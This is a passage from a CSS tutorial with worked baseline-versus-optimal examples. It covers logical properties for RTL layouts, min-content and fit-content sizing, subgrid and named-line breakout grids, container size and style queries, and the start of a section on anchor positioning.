- **Weakness — Directional SVG icons (arrows `→`, chevrons) still need explicit `:dir(rtl)` mirroring.** Logical properties flip layout boxes automatically, while asymmetric directional icons (`→` meaning "next") need `.icon-directional:dir(rtl) { transform: scaleX(-1); }`.

> **Tip**
>
> Have a `<figure>` with a `320px` screenshot and a `700px`-long `<figcaption>` sentence that pushes `<figure>` way wider than the image? Set **`figure { inline-size: min-content; }`** (with `img { max-inline-size: none }` or `inline-size: 320px`): the `320px` image becomes the widest unbreakable item (`min-content`), forcing `<figcaption>` to wrap neatly at the exact `320px` width of whatever image sits above it!

### Questions

1. Internationalize an English-Only Callout & Icon Button Bar for RTL (`dir="rtl"`) With Zero Duplicate Rules

```text
Scenario: An existing callout uses `border-left: 3px solid #2dd4bf; padding-left: 16px; text-align: left;` and a `"Next →"` button uses `margin-left: auto;` with a right-pointing SVG arrow.
Bug when `<html lang="ar" dir="rtl">` renders: the accent stripe stays stuck on the left (at the end of Arabic lines instead of the start!), `"Next"` stays pinned to the wrong side, and the arrow points backward! Refactor to pure logical properties + `:dir(rtl)`.
```

#### 1. Baseline: Physical `left`/`right` Properties **Broken Layout in Arabic / Hebrew (`dir="rtl"`)**

Physical `left` ignores document directionality completely.

```html
<div class="callout-physical" dir="rtl">
    <p>تشفير حركة المرور بين الخدمات</p>
    <button class="next-physical" type="button">التالي &rarr;</button>
</div>
<!-- RTL defect: border sits on trailing left side instead of leading right side! -->
```

```css
.callout-physical {
    border-left: 3px solid #2dd4bf;
    padding-left: 16px;
    text-align: left;
}
.next-physical {
    margin-left: auto;
}
```

#### 2. Optimal: Flow-Relative Logical Properties + `:dir(rtl)` Directional Icon Mirror **Works in LTR, RTL & Vertical Modes**

Replace every physical `left`/`right` with `inline-start`/`inline-end` and mirror directional arrows via `:dir(rtl)`.

```html
<div class="callout-logical">
    <p>Encrypted east-west traffic across every region.</p>
    <button class="next-btn" type="button">
        <span>Continue</span>
        <svg class="icon-next" width="16" height="16" viewBox="0 0 24 24" aria-hidden="true">
            <path d="M5 12h14M13 6l6 6-6 6" stroke="currentColor" stroke-width="2" fill="none" />
        </svg>
    </button>
</div>
<!-- Under <html dir="ltr">: border on left, button pushed right, arrow points right -->
<!-- Under <html dir="rtl">: border on right, button pushed left, arrow flips left automatically! -->
```

```css
.callout-logical {
    display: flex;
    align-items: center;
    gap: 1rem;
    border-inline-start: 3px solid #2dd4bf;
    padding-block: 0.75rem;
    padding-inline: 1rem;
    text-align: start;
}

.next-btn {
    display: inline-flex;
    align-items: center;
    gap: 0.375rem;
    margin-inline-start: auto;
}

.icon-next:dir(rtl) {
    transform: scaleX(-1);
}
```

> **Interactive animation:** `q26-logical-rtl`

2. Auto-Wrap `<figcaption>` Strictly to Unknown Variable Image Width (`min-content` Trick)

```text
Scenario: Authors upload diagrams of varying widths (`280px`, `440px`, `520px`) inside `<figure><img><figcaption>Long 3-sentence caption...</figcaption></figure>`.
Goal: Without hardcoding pixel widths per figure, force `<figcaption>` to wrap to the exact width of its sibling `<img>` (while never overflowing narrow mobile screens).
```

#### 1. Baseline: Unconstrained Block `<figure>` **Caption Stretches 900px Past 280px Image**

`<figcaption>` stretches across the entire article width while the `280px` diagram sits stranded in the corner.

```html
<figure class="fig-wide-bug">
    <img src="/diag-280.svg" width="280" height="180" alt="Shard ring" />
    <figcaption>Consistent hashing ring distributing 1,024 virtual tokens across three physical storage nodes.</figcaption>
</figure>
```

```css
.fig-wide-bug {
    margin: 0;
}
```

#### 2. Optimal: `display: table` / `inline-size: min-content` With `max-inline-size: 100%` **Caption Matches Image Width**

Inside `inline-size: min-content; max-inline-size: 100%` (or Grid `grid-template-columns: min-content`), the unbreakable `<img>` sets the `min-content` ceiling, and `<figcaption>` wraps cleanly underneath at that exact width!

```html
<figure class="fig-tight">
    <img src="/diag-280.svg" width="280" height="180" alt="Shard ring" />
    <figcaption>Consistent hashing ring distributing 1,024 virtual tokens across three physical storage nodes.</figcaption>
</figure>
<!-- Desktop: figure + caption both measure exact 280px wide! On 240px screen: shrinks safely to 240px -->
```

```css
.fig-tight {
    inline-size: min-content;
    max-inline-size: 100%;
    margin-inline: auto;
}

.fig-tight img {
    display: block;
    max-inline-size: 100%;
    block-size: auto;
}

.fig-tight figcaption {
    margin-block-start: 0.5rem;
    font-size: 0.875rem;
    color: #94a3b8;
}
```

3. Shrink-Wrapped Centered Chat Bubble That Wraps Cleanly Past `75%` Width (`fit-content`)

```text
Scenario: A chat message bubble saying `"Got it!"` should shrink-wrap tightly to `~72px` wide, whereas a 40-word reply should grow up to `min(75%, 36rem)` and wrap cleanly onto multiple lines.
```

#### 1. Baseline: Fixed `width: 75%` or Unbounded `max-content` **Giant Empty Short Bubble or Overflow**

`width: 75%` turns `"Got it!"` into an awkward `540px`-wide empty plank; `width: max-content` shoots a 40-word sentence off screen.

```html
<p class="bubble-bad">Got it!</p>
```

```css
.bubble-bad {
    width: 75%; /* 540px wide box for 7 characters! */
}
```

#### 2. Optimal: `inline-size: fit-content` + `max-inline-size: min(75%, 36rem)` **Tight on Short, Safe Wrap on Long**

`fit-content` hugs short strings tightly and wraps naturally once constrained by `max-inline-size`.

```html
<p class="chat-bubble">Got it!</p>
<p class="chat-bubble is-outgoing">Deployed v2.14.0 across all three availability zones with zero dropped connections.</p>
<!-- Bubble 1: ~74px tight pill | Bubble 2: wraps cleanly at min(75%, 36rem), aligned to inline-end -->
```

```css
.chat-bubble {
    inline-size: fit-content;
    max-inline-size: min(75%, 36rem);
    padding: 0.625rem 0.875rem;
    border-radius: 14px;
    background: #171c22;
}

.chat-bubble.is-outgoing {
    margin-inline-start: auto;
    background: #0f766e;
}
```

---

<a id="27-advanced-grid-subgrid-and-named-lines"></a>

## 27. Advanced CSS Grid: `subgrid`, Named Lines & Breakout Layouts

### Theory

- **Cross-Card Row Alignment** `grid-template-rows: subgrid` <!-- great -->
- **Required Span on Card** `grid-row: span 3` <!-- ok -->
- **Full-Bleed Article Pattern** `[full-start] … [content-start]` <!-- great -->
- **`grid-auto-flow: dense` Tab Trap** `Scrambles Visual vs Tab Order!` <!-- bad -->

Basic CSS Grid aligns direct children of a grid container; **Advanced CSS Grid** extends track alignment **down into grandchildren** (`subgrid`) and replaces negative-margin full-bleed hacks with **Named Grid Lines**.

1. **`subgrid` Solves Cross-Card Internal Row Alignment:**
   - Suppose three pricing cards sit in a 3-column grid, and each card contains `[Title]`, `[Feature Description]`, and `[Price Footer]`. Even if Card 2's title wraps onto **3 lines** while Cards 1 and 3 have **1-line** titles, independent nested grids inside each card cannot see each other's title heights — leaving every card's description and divider starting at jagged vertical offsets!
   - Setting **`grid-row: span 3; display: grid; grid-template-rows: subgrid;`** on `.card` makes each card's three internal children participate directly in the **parent grid's shared row tracks**! Row 1 expands to the tallest title across the row (`58px`), Row 2 expands to the tallest description (`112px`), and Row 3 aligns every footer horizontally across the entire row!
   - Note: `gap` on the parent grid is inherited by the subgrid automatically, though you can override `row-gap: 8px` locally on the `.card` subgrid!
2. **Named Grid Lines for Full-Bleed Article "Breakout" Layouts (Zero `100vw` Scrollbar Bugs!):**
   - Instead of wrapping every paragraph in `<div class="container">` and hacking full-bleed diagrams with `margin-left: calc(50% - 50vw)` (which causes horizontal scrollbars whenever a desktop vertical scrollbar is present!), define one 5-track named-line column template on `<article>`:
   - `grid-template-columns: [full-start] minmax(1rem, 1fr) [popout-start] minmax(0, 4rem) [content-start] min(65ch, 100% - 2rem) [content-end] minmax(0, 4rem) [popout-end] minmax(1rem, 1fr) [full-end];`
   - Default children sit in `grid-column: content;` (`content-start / content-end`), wide figures span `grid-column: popout;`, and edge-to-edge banners span `grid-column: full;` — **zero `100vw` bugs, zero extra wrapper `<div>`s**!
3. **`grid-auto-flow: dense` Visual-vs-Keyboard Warning:** `dense` backfills small items into earlier empty gaps left by large `span 2` items — fine for non-interactive photo collages, **forbidden for interactive buttons/cards** because keyboard `Tab` jumps backward and forward erratically across the screen (WCAG 2.4.3 Focus Order violation)!

```text
Example 1: Named-Line Breakout Grid (`full`, `popout`, `content`)

|<------------------------------------------- full ------------------------------------------->|
|   1fr gutter   |<------------------------- popout ------------------------->|   1fr gutter   |
|                |  0..4rem  |<------------- content ------------>|  0..4rem  |                |
[full-start]          [popout-start]     [content-start]  [content-end] [popout-end]    [full-end]

  p, h2, ul  --> grid-column: content   (capped at comfortable 65ch reading measure)
  pre, figure--> grid-column: popout    (wider 65ch + 8rem code/diagram stage)
  .banner    --> grid-column: full      (100% edge-to-edge without 100vw scrollbar overflow!)
```

> **Analogy**  shelves
>
> **Picture it — continuous wall-mounted shelf brackets (`subgrid`)**
>
> Putting three independent bookcases side by side leaves every bookcase's shelves at incompatible heights. **`subgrid`** mounts continuous slotted steel tracks across the entire wall so Shelf 1, Shelf 2, and Shelf 3 lock onto the **exact same horizontal laser line** across all three columns, even when Column 2 holds an oversized art book on the top shelf.

> **Interactive animation:** `t27-subgrid-breakout`

```javascript
// Exact CSS `grid-template-rows: subgrid` shared track-height solver across sibling cards
function solveSubgridRowHeights(cardPartHeights) {
    const partCount = cardPartHeights[0].length;
    return Array.from({ length: partCount }, (_, rowIdx) =>
        Math.max(...cardPartHeights.map((card) => card[rowIdx]))
    );
}

// Card 1: [32, 64, 44], Card 2 (3-line title): [58, 40, 44], Card 3 (long body): [32, 112, 44]
console.log(
    JSON.stringify(
        solveSubgridRowHeights([
            [32, 64, 44],
            [58, 40, 44],
            [32, 112, 44],
        ])
    )
); // [58,112,44]
```

- **Strength — `subgrid` keeps semantic `<article>` card wrappers intact.** You never have to flatten titles, bodies, and footers out into disconnected bare grid cells just to align them visually.
- **Weakness — Forgetting `grid-row: span 3` on a `subgrid` card collapses all 3 children into a single row track!** A subgrid does not add implicit tracks for its children unless the subgrid item explicitly spans the matching number of tracks on its parent (`grid-row: span 3`).

> **Warning**
>
> Every time you add a 4th direct child inside a `grid-row: span 3; grid-template-rows: subgrid` card without updating `span 3` → `span 4`, children #3 and #4 pile on top of each other in the final row track! Group variable optional badges inside one of the 3 structural wrappers (`<header>`, `<div class="card-body">`, `<footer>`).

### Questions

1. Align Card Headers, Badges, Descriptions, and Price Footers Horizontally Across a Responsive Grid (`subgrid`)

```text
Scenario: Build a responsive `auto-fit` pricing card grid where each `<article class="tier-card">` has `<header>`, `<div class="tier-body">`, and `<footer>`. Regardless of whether cards wrap into 3 columns on desktop, 2 columns on tablet, or 1 column on mobile, every card on the same horizontal row must align its `<header>`, `.tier-body`, and `<footer>` tracks!
```

#### 1. Baseline: Independent Flex Column Cards **Titles & Dividers Misaligned Across Siblings**

`margin-top: auto` on `<footer>` aligns only the very bottom edge, leaving `<header>` bottom borders and `.tier-body` starting lines jagged whenever one card has a 2-line title!

```html
<div class="tier-grid-jagged">
    <article class="tier-card-flex">
        <header><h3>Pro</h3></header>
        <div class="tier-body"><p>Up to 10 clusters.</p></div>
        <footer>$49/mo</footer>
    </article>
    <article class="tier-card-flex">
        <header><h3>Enterprise Dedicated Multi-Region</h3></header>
        <div class="tier-body"><p>Unlimited clusters.</p></div>
        <footer>$299/mo</footer>
    </article>
</div>
<!-- Visual defect: Pro's body starts 28px higher than Enterprise's body right next to it! -->
```

```css
.tier-grid-jagged {
    display: grid;
    grid-template-columns: repeat(auto-fit, minmax(min(100%, 240px), 1fr));
    gap: 16px;
}
.tier-card-flex {
    display: flex;
    flex-direction: column;
}
```

#### 2. Optimal: `grid-auto-rows: auto` Parent + `grid-row: span 3; grid-template-rows: subgrid` Card **Laser-Aligned Rows**

Spanning `3` implicit rows per card (`auto 1fr auto` or `auto` tracks with internal spacing) locks `<header>`, `.tier-body`, and `<footer>` onto shared horizontal tracks per row automatically — even across responsive `auto-fit` wrapping!

```html
<div class="tier-grid">
    <article class="tier-card">
        <header><h3>Pro</h3></header>
        <div class="tier-body"><p>Up to 10 clusters with automated daily snapshots.</p></div>
        <footer>$49 / month</footer>
    </article>
    <article class="tier-card">
        <header><h3>Enterprise Dedicated Multi-Region</h3></header>
        <div class="tier-body"><p>Unlimited clusters.</p></div>
        <footer>$299 / month</footer>
    </article>
</div>
<!-- Row 1 (<header>), Row 2 (.tier-body), and Row 3 (<footer>) align to identical y-coordinates per grid row! -->
```

```css
.tier-grid {
    display: grid;
    grid-template-columns: repeat(auto-fit, minmax(min(100%, 240px), 1fr));
    column-gap: 1.25rem;
    row-gap: 0; /* Vertical card gap handled or overridden cleanly */
}

.tier-card {
    display: grid;
    grid-row: span 3;
    grid-template-rows: subgrid;
    row-gap: 0.75rem; /* Local vertical spacing inside each card */
    margin-block-end: 1.25rem;
    padding: 1.25rem;
    border: 1px solid #28303a;
    border-radius: 12px;
}

.tier-card header {
    border-bottom: 1px solid #1e252d;
    padding-block-end: 0.75rem;
}
/* Both cards' header bottom borders draw one continuous horizontal line across the screen! */
```

> **Interactive animation:** `q27-subgrid-cards`

2. Replace `100vw` Negative-Margin Full-Bleed Hack With Named-Line Breakout Article Grid

```text
Scenario: Long-form blog posts need `65ch` centered prose, slightly wider `85ch` code blocks (`.popout`), and edge-to-edge full-bleed callout banners (`.full-bleed`) — WITHOUT the `width: 100vw; margin-left: calc(50% - 50vw)` bug that creates a `15px` horizontal scrollbar on Windows/Linux desktops!
```

#### 1. Baseline: `width: 100vw; margin-left: calc(50% - 50vw)` **15px Horizontal Scrollbar Bug!**

`100vw` includes the vertical browser scrollbar width (`~15px`), overflowing `<body>` (`100%` minus `15px`)!

```html
<article class="post-legacy">
    <p>Centered 65ch prose...</p>
    <div class="full-bleed-vw">Edge-to-edge banner</div>
</article>
<!-- On Windows Chrome with visible vertical scrollbar: 15px unwanted horizontal page scroll! -->
```

```css
.post-legacy {
    max-width: 65ch;
    margin-inline: auto;
}
.full-bleed-vw {
    width: 100vw;
    margin-left: calc(50% - 50vw);
}
```

#### 2. Optimal: Named-Line `[full-start] ... [popout-start] ... [content-start]` Breakout Grid **Zero Scrollbar Overflow**

Named lines `-start` and `-end` automatically create matching named grid areas (`content`, `popout`, `full`) constrained strictly to `100%` available width!

```html
<article class="breakout-article">
    <h1>Zero-Copy Packet Ring</h1>
    <p>Standard prose flows comfortably inside the 65ch content column.</p>
    <pre class="popout"><code data-lang="bash">ethtool -g eth0 # RX: 4096</code></pre>
    <aside class="full-bleed">Full-width architecture callout with 0px horizontal overflow</aside>
</article>
```

```css
.breakout-article {
    display: grid;
    grid-template-columns:
        [full-start] minmax(1rem, 1fr)
        [popout-start] minmax(0, 5rem)
        [content-start] min(65ch, 100% - 2rem) [content-end]
        minmax(0, 5rem) [popout-end]
        minmax(1rem, 1fr) [full-end];
}

.breakout-article > * {
    grid-column: content;
}

.breakout-article > .popout {
    grid-column: popout;
}

.breakout-article > .full-bleed {
    grid-column: full;
}
```

3. Why `grid-auto-flow: dense` Fails WCAG 2.4.3 on Interactive Dashboards (and Safe Visual Alternatives)

```text
Scenario: A dashboard renders 6 focusable widget cards where Card #3 spans 2 columns, leaving a 1-column hole on Row 1. Enabling `grid-auto-flow: dense` pulls Card #4 visually up into Row 1 BEFORE Card #3.
Show what happens when a keyboard user presses `Tab` through Cards 1 -> 2 -> 3 -> 4 and how to fix layout density without scrambling focus order.
```

#### 1. Baseline: `grid-auto-flow: dense` on Interactive Controls **Scrambles Visual vs Keyboard Tab Path**

Visual reading order becomes `1 → 2 → 4 → 3`, while `Tab` jumps `1 → 2 → (down to Row 2: 3) → (back up to Row 1: 4) → (down to Row 2: 5)`!

```html
<div class="widget-grid-dense">
    <a href="#w1">1. CPU</a>
    <a href="#w2">2. RAM</a>
    <a class="span-2" href="#w3">3. Wide Latency Histogram</a>
    <a href="#w4">4. Disk IOPS (hoisted visually ahead of #3!)</a>
</div>
<!-- WCAG 2.4.3 Focus Order FAILURE: keyboard focus zig-zags down then backward up the page! -->
```

```css
.widget-grid-dense {
    display: grid;
    grid-template-columns: repeat(3, 1fr);
    grid-auto-flow: dense;
}
.span-2 {
    grid-column: span 2;
}
```

#### 2. Optimal: Match Source Order to Grid Spans (or Span Full Row Below Breakpoints) **Focus Order === Visual Order**

Order featured wide widgets purposefully in DOM order (e.g. `#1 Wide` + `#2 Compact` = 3 cols on Row 1) so visual reading order and `Tab` focus order never diverge.

```html
<div class="widget-grid-accessible">
    <a class="span-2" href="#w1">1. Wide Latency Histogram</a>
    <a href="#w2">2. CPU</a>
    <a href="#w3">3. RAM</a>
    <a href="#w4">4. Disk IOPS</a>
</div>
<!-- Row 1: [1 (span 2), 2] | Row 2: [3, 4] -> 0 holes AND Tab order 1->2->3->4 matches visual left-to-right! -->
```

```css
.widget-grid-accessible {
    display: grid;
    grid-template-columns: repeat(3, minmax(0, 1fr));
    gap: 1rem;
}

.span-2 {
    grid-column: span 2;
}
```

---

<a id="28-container-queries-size-and-style"></a>

## 28. Container Queries: Size (`@container`), `cqi` Units & Style Queries

### Theory

- **Standard Width Container** `container-type: inline-size` <!-- great -->
- **Shorthand (`name / type`)** `container: card / inline-size` <!-- great -->
- **Container Inline Unit** `1cqi = 1% container width` <!-- great -->
- **Self-Query Trap** `A Container CANNOT Query Itself!` <!-- ok -->

Viewport `@media` queries only know how wide the **entire browser window** is (`1440px`). They have zero idea whether your `<ProductCard>` is currently rendered inside a wide `920px` main feed, a `380px` 2-column grid cell, or a `260px` right-hand "Related Items" rail! **Container Queries (`@container`)** make components genuinely modular by letting children query the **actual pixel/rem size (or custom-property style!) of an ancestor container**.

1. **Declaring a Query Container (`container-type: inline-size` vs `size`):**
   - `container-type: inline-size` enables querying the container's inline width (`@container (inline-size >= 26rem)`). Crucially, it applies size containment **only along the inline axis**, so the container's **block height still grows naturally with its children**!
   - Never use `container-type: size` (2D containment) unless the container already has an explicit external height (like a fixed grid shell or viewport pane), because `size` containment collapses an auto-height container to **`0px` tall**!
   - Name containers explicitly (`container: card-slot / inline-size;`) so nested queries `@container card-slot (inline-size >= 28rem)` target the exact intended wrapper instead of stopping at an accidental closer container.
2. **Fundamental Invariant — A Container Cannot Style Itself Inside `@container`!**
   - To avoid infinite layout oscillation loops (*"when `.card` >= 400px, set `.card { width: 300px }`"*), `@container` rules only match **descendants** of the query container, never the query container element itself! Put `container-type: inline-size` on the **outer slot/wrapper** (`.card-slot` or `<li>`) and style `.card` inside it!
3. **Container Query Length Units (`cqi`, `cqb`, `cqmin`, `cqmax`):**
   - `1cqi` = `1%` of the nearest query container's inline size (`clamp(1rem, 4cqi, 1.75rem)` scales card heading text smoothly proportional to **the card's own slot width**, not the browser window!).
4. **Container Style Queries (`@container style(--variant: featured)`):**
   - Query computed CSS custom property values on an ancestor container, letting `<article style="--tone: warning">` toggle multi-property child badges, borders, and icons from one semantic custom-property token!

```text
Example 1: Same `<ArticleCard>` Rendered Twice on One `1440px` Desktop Page

1440px Browser Window:
+--------------------------------------------------+  +------------------------+
| Main Feed Slot (`container-type: inline-size`)   |  | Sidebar Slot (280px)   |
| inline-size = 860px >= 420px                     |  | inline-size = 280px    |
|  +---------------+----------------------------+  |  |  +------------------+  |
|  | [Thumbnail]   | Horizontal Split Card!     |  |  |  | [Thumbnail]      |  |
|  |               | Title scales via 3.5cqi    |  |  |  +------------------+  |
|  +---------------+----------------------------+  |  |  | Compact Stack!   |  |
+--------------------------------------------------+  +------------------------+
(With `@media (width >= 768px)`, the 280px sidebar card would have been crushed into a broken 2-column split!)
```

> **Analogy** 🪴
>
> **Picture it — bonsai pot sensor vs city weather report**
>
> `@media` checks the **city-wide weather forecast** (*"It's sunny outside across the whole 1440px window"*). `@container` measures the **actual pot the plant is sitting in** (*"My own pot is only 280px wide, so stay compact even inside a huge greenhouse"*).

> **Interactive animation:** `t28-container-queries`

```javascript
// Demonstrates why `@container` beats `@media` for reusable components placed in narrow sidebars
function resolveCardLayout(viewportPx, slotPx, queryKind) {
    const measuredWidth = queryKind === "container" ? slotPx : viewportPx;
    return measuredWidth >= 420 ? "horizontal-split" : "compact-stack";
}

// On a 1440px desktop monitor inside a 300px right-hand sidebar:
console.log(resolveCardLayout(1440, 300, "media"));     // horizontal-split (CRUSHED in 300px!)
console.log(resolveCardLayout(1440, 300, "container")); // compact-stack (FITS 300px cleanly!)
```

- **Strength — True write-once drop-anywhere components.** Drop `<MediaCard>` into a 1-col sidebar, 3-col grid, or full-width hero slot and it picks compact stack, horizontal split, or featured banner layout automatically.
- **Weakness — `container-type: inline-size` establishes layout, style, and inline-size containment (creating a new Stacking Context and `position: fixed` containing block!).** Keep `popover` / `<dialog>` Top-Layer overlays in mind if tooltips live inside query containers.

> **Warning**
>
> Two classic `@container` beginner bugs:
> 1. Putting `container-type: inline-size` on `.card` and then writing `@container (inline-size >= 400px) { .card { ... } }` — **never matches**, because `.card` cannot query itself! Wrap `.card` inside `.card-wrap { container: card / inline-size; }`.
> 2. Putting `container-type: inline-size` on a **flex item without `flex: 1` or explicit width**: because inline-size containment ignores intrinsic child width when sizing the container itself, an unflexed flex item with `container-type: inline-size` collapses to **`0px` wide**! Always put `container-type: inline-size` on a grid cell or stretched/flexed wrapper (`inline-size: 100%` / `flex: 1`).

### Questions

1. Build a Drop-Anywhere `<EpisodeCard>` That Adapts Across Sidebar (`260px`), Grid (`440px`), and Hero (`760px`) Slots

```text
Scenario: One `<EpisodeCard>` HTML markup appears in three places simultaneously on a `1440px` desktop page: a `260px` sidebar, a `440px` 2-column grid, and a `760px` featured slot.
Requirements:
  1. `< 24rem` (`384px`): vertical stack (image above title).
  2. `24rem .. 42rem`: 2-column horizontal split (`140px 1fr`), hiding long transcript summary.
  3. `>= 42rem` (`672px`): wide 2-column showcase (`240px 1fr`) revealing transcript summary and scaling title fluidly via `cqi`.
```

#### 1. Baseline: Self-Targeting `.episode-card` With `container-type: size` **`0px` Height Collapse + Never Matches!**

`container-type: size` collapses height to `0px`, and `.episode-card` querying itself matches nothing!

```html
<article class="episode-card-bug">
    <img src="/ep12.avif" width="240" height="160" alt="Episode 12" />
    <h3>Zero-Downtime Schema Migrations</h3>
</article>
<!-- Defect 1: height collapses to 0px due to `size` containment! -->
<!-- Defect 2: @container rule targeting .episode-card-bug itself NEVER matches! -->
```

```css
.episode-card-bug {
    container-type: size; /* Collapses auto height to 0px! */
}
@container (min-width: 24rem) {
    .episode-card-bug { display: flex; } /* Self-query NEVER matches! */
}
```

#### 2. Optimal: Named `.episode-slot` (`inline-size`) Styling Inner `.episode-card` + `cqi` Fluid Title **3 Layouts Simultaneously on 1 Page**

Place `container: episode / inline-size` on `.episode-slot`, and adapt `.episode-card` + `.episode-summary` across `24rem` and `42rem` container thresholds!

```html
<!-- Drop this exact markup inside a 260px <aside>, 440px grid cell, or 760px <main> slot -->
<div class="episode-slot">
    <article class="episode-card">
        <img src="/ep12.avif" width="240" height="160" alt="Episode 12 cover" />
        <div class="episode-meta">
            <h3 class="episode-title">Zero-Downtime Schema Migrations</h3>
            <p class="episode-summary">Expand-and-contract dual writes without table locks.</p>
        </div>
    </article>
</div>
<!-- On ONE 1440px desktop screen: renders stacked in sidebar, 2-col compact in grid, and 2-col expanded in hero! -->
```

```css
.episode-slot {
    container: episode / inline-size;
}

/* 1. Default (< 24rem): compact vertical stack */
.episode-card {
    display: grid;
    gap: 0.75rem;
    padding: 1rem;
    border: 1px solid #28303a;
    border-radius: 12px;
}

.episode-title {
    font-size: clamp(1rem, 3.5cqi + 0.5rem, 1.5rem); /* Scales with SLOT width, not window! */
}

.episode-summary {
    display: none;
}

/* 2. Mid-width slot (24rem .. 42rem): 2-column horizontal split */
@container episode (inline-size >= 24rem) {
    .episode-card {
        grid-template-columns: 140px minmax(0, 1fr);
        align-items: center;
    }
}

/* 3. Wide featured slot (>= 42rem): showcase split + visible summary */
@container episode (inline-size >= 42rem) {
    .episode-card {
        grid-template-columns: 240px minmax(0, 1fr);
        gap: 1.5rem;
    }
    .episode-summary {
        display: block;
    }
}
```

> **Interactive animation:** `q28-container-card`

2. Fix a Flex Item Collapsing to `0px` Wide When `container-type: inline-size` Is Added

```text
Scenario: Inside `<div style="display: flex">`, a developer adds `container-type: inline-size` directly to `<div class="main-col">` without `flex: 1` or `width`. Suddenly `.main-col` collapses to `0px` wide! Explain why size containment causes this and fix it.
```

#### 1. Baseline: Unflexed Flex Item With `container-type: inline-size` **Collapses to `0px` Width!**

Inline-size containment tells the layout engine to treat the container's intrinsic content contribution as **`0px`**, so a default `flex: 0 1 auto` flex item computes `0px` basis and `0` grow!

```html
<div class="row-flex">
    <aside class="rail">220px Rail</aside>
    <div class="main-col-collapsed">Content vanishes at 0px width!</div>
</div>
```

```css
.row-flex {
    display: flex;
}
.rail {
    inline-size: 220px;
}
.main-col-collapsed {
    container-type: inline-size; /* Intrinsic width contribution = 0px -> flex: 0 1 auto shrinks to 0! */
}
```

#### 2. Optimal: Explicit Extrinsic Track Sizing (`flex: 1; min-inline-size: 0` or CSS Grid `minmax(0, 1fr)`) **Full Remaining Width**

Give the query container extrinsic sizing from outside (`flex: 1; min-inline-size: 0;` in Flex, or a stretched Grid track).

```html
<div class="row-flex">
    <aside class="rail">220px Rail</aside>
    <div class="main-col">Fills remaining space cleanly and measures exact cqi!</div>
</div>
```

```css
.row-flex {
    display: flex;
    gap: 1.5rem;
}

.rail {
    flex: 0 0 220px;
}

.main-col {
    flex: 1 1 0%;
    min-inline-size: 0;
    container: main-slot / inline-size;
}
```

3. Semantic Token-Driven Alerts Using Container Style Queries (`@container style(--status: critical)`)

```text
Scenario: Allow consumers to write `<aside class="status-banner" style="--status: critical">` and have inner `.banner-icon`, `.banner-badge`, and border accents reconfigure from one custom-property declaration.
```

#### 1. Baseline: Scattering Multiple Modifier Classes Across Children **Verbose Coupling**

Requires consumers to remember three synchronized child classes (`.banner--critical`, `.badge--critical`, `.icon--critical`).

```html
<aside class="banner banner--critical">
    <span class="badge badge--critical">P1</span>
    <p>Replication lag exceeded 30s.</p>
</aside>
```

```css
.banner--critical { border-color: #f43f5e; }
.badge--critical  { background: #f43f5e; }
```

#### 2. Optimal: `@container style(--status: critical)` Style Query (With `@supports` Guard) **Single Custom-Property API**

Style queries match descendants whenever a container's computed custom property matches `--status: critical` (note: style queries work on *any* element automatically without needing `container-type: inline-size`!).

```html
<aside class="status-banner" data-status="critical" style="--status: critical">
    <span class="status-badge">Alert</span>
    <p>Replication lag exceeded 30s.</p>
</aside>
```

```css
.status-banner {
    --status: info;
    --_tone: #38bdf8;
    border-inline-start: 3px solid var(--_tone);
    padding: 0.75rem 1rem;
}

.status-banner[data-status="critical"] {
    --_tone: #f43f5e; /* Progressive baseline fallback */
}

@container style(--status: critical) {
    .status-badge {
        background: rgb(244 63 94 / 0.18);
        color: #fda4af;
        border: 1px solid rgb(244 63 94 / 0.4);
    }
}
```

---

<a id="29-anchor-positioning-and-overlays"></a>

## 29. CSS Anchor Positioning & Collision-Aware Overlays

### Theory

- **Declare Anchor Target** `anchor-name: --user-btn` <!-- great -->
- **Attach Top-Layer Overlay** `position-anchor: --user-btn` <!-- great -->
- **Viewport Collision Flip** `position-try-fallbacks: flip-block` <!-- great -->
- **JS `scroll`/`resize` Listeners** `0 Required!` <!-- great -->

Promoting a `[popover]` or `<dialog>` to the browser **Top Layer** (Topic 20) frees it from `overflow: hidden` and `z-index` traps — yet by default, a Top-Layer popover sits in the middle of the viewport because it is no longer a child of a `position: relative` button! Historically, tethering a menu to a button and flipping it upward near the bottom of the screen required 15 KB JavaScript positioning engines (Popper / Floating UI) polling `getBoundingClientRect()` on every scroll frame. **CSS Anchor Positioning** solves tethering, sizing, and viewport-collision flipping natively on the browser's layout engine!

1. **Two-Line Declarative Tethering (`anchor-name` + `position-anchor`):**
   - Give the trigger element a dashed-ident name: **`.trigger { anchor-name: --profile-btn; }`** (note: when paired with HTML `popovertarget`, modern browsers even wire an **implicit anchor** automatically!).
   - Attach any `position: fixed` or `position: absolute` (including Top-Layer `[popover]`) element to it via **`.menu { position: fixed; position-anchor: --profile-btn; }`**.
2. **Two Ergonomic Placement Models (`position-area` vs `anchor()`):**
   - **3×3 Grid Placement (`position-area`):** Imagine a 3×3 tic-tac-toe grid drawn around the anchor element (`block-start` / `center` / `block-end` × `inline-start` / `center` / `inline-end`). Writing **`position-area: block-end span-inline-end;`** places the menu directly **below** the button, aligned with its left (`inline-start`) edge and allowed to grow rightward!
   - **Exact Edge Math (`anchor()` & `anchor-size()`):** Reference exact anchor edges inside `inset` properties (`top: calc(anchor(bottom) + 8px); left: anchor(left);`) and match the trigger's exact width on combobox dropdowns via **`min-inline-size: anchor-size(width);`**!
3. **Automatic Viewport Collision Flipping (`position-try-fallbacks`):**
   - **`position-try-fallbacks: flip-block, flip-inline, flip-block flip-inline;`** tells the browser: if placing the menu below the button (`block-end`) would overflow the bottom of the viewport, **automatically flip it above the button (`block-start`)** — updating live at 120 fps during scrolling with **zero main-thread JavaScript**!

```text
Example 1: The 3×3 `position-area` Grid Around an Anchor Button

         inline-start          center           inline-end
       +------------------+----------------+------------------+
block- | block-start      | block-start    | block-start      |  <-- `flip-block` jumps up here
start  | inline-start     | center (Tip!)  | inline-end       |      when bottom clips viewport!
       +------------------+----------------+------------------+
center | center           |   [ ANCHOR ]   | center           |
       | inline-start     |   [ BUTTON ]   | inline-end       |
       +------------------+----------------+------------------+
block- | block-end        | block-end      | block-end        |  <-- Default dropdown below button
end    | inline-start     | center         | inline-end       |
       +------------------+----------------+------------------+
```

> **Analogy** 🧲
>
> **Picture it — magnetic drone following a moving badge**
>
> `position: absolute` inside `position: relative` ties a balloon to your wrist with a short string — walk under a low doorway (`overflow: hidden`) and the balloon gets chopped off. **Top Layer + CSS Anchor Positioning** flies a silent drone up in unobstructed airspace directly over your magnetic badge (`--profile-btn`): as you scroll near the south wall of the room, the drone automatically swings to the north side of your shoulder (`flip-block`) so it never hits the wall.

